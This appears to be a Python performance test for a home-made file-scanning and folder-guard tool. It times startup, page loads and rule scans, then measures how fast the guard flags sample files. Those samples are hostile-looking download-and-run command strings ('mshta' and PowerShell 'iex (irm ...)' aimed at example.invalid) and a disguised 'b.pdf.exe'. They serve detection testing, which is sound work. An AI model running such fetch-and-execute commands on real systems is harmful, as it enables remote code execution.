"""Measures how fast the app opens and how fast the guard notices new files. Harmless files in a temporary folder."""
import os, sys, tempfile, time
t0 = time.perf_counter()
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
os.environ["SECONDOPINION_HOME"] = tempfile.mkdtemp()
import tkinter as tk
from secondopinion import config, engine, gui, scanner, store, system, watcher
from secondopinion import firstwall; firstwall.ask = lambda *a: None      # samples must not alarm the real antivirus
t1 = time.perf_counter()
print(f"loading code: {t1 - t0:.2f}s")
root = tk.Tk()
app = gui.App(root, dict(config.DEFAULTS, ai=False, sound=False, popups=False))
root.update()
print(f"window ready after: {time.perf_counter() - t1:.2f}s")
for page in ("scan", "paste", "results", "tools", "history", "detect", "settings", "home"):
    t = time.perf_counter(); app.go(page); root.update(); print(f"  page {page}: {time.perf_counter() - t:.2f}s")
app.closed = True; root.destroy()
t = time.perf_counter(); snap = watcher.snapshot(watcher.default_folders()); print(f"one look at the guarded folders: {time.perf_counter() - t:.2f}s for {len(snap)} files")
W = os.environ["SystemRoot"] + r"\System32"
for p in (W + r"\notepad.exe", sys.executable, W + r"\shell32.dll"):
    d = open(p, "rb").read()
    a = time.perf_counter(); scanner.analyze(os.path.basename(p), d); b = time.perf_counter(); s = scanner.signature(p); c = time.perf_counter()
    print(f"{os.path.basename(p)} {len(d) >> 10} KB: rules {b - a:.2f}s, signature {c - b:.2f}s {s[0]}")
for n, d in (("small.bat", b"mshta http://example.invalid/a"), ("30kb.ps1", b"$a = Get-Item 'x' # comment text here\n" * 800), ("300kb.js", b"function a(b){return b.c(1)}\n" * 10000), ("1mb.js", b"var a={b:1,c:'text'};" * 50000)):
    a = time.perf_counter(); scanner.analyze(n, d); print(f"{n}: rules {time.perf_counter() - a:.2f}s")
e = engine.Engine(dict(config.DEFAULTS, ai=False, guard=True, folders=[tempfile.mkdtemp()]))
e.apply_guards(); time.sleep(2.5)
times = {}
for n, d in (("a.bat", b"mshta http://example.invalid/a"), ("b.pdf.exe", b"MZ"), ("c.ps1", b"iex (irm http://example.invalid/a)")):
    p = os.path.join(e.cfg["folders"][0], n)
    with open(p, "wb") as f: f.write(d)
    t = time.perf_counter()
    while time.perf_counter() - t < 15:
        try:
            k, v = e.events.get(timeout=.05)
            if k == "report" and v[0].name == n: break
        except engine.queue.Empty: pass
    print(f"guard caught {n} after {time.perf_counter() - t:.2f}s")
os._exit(0)
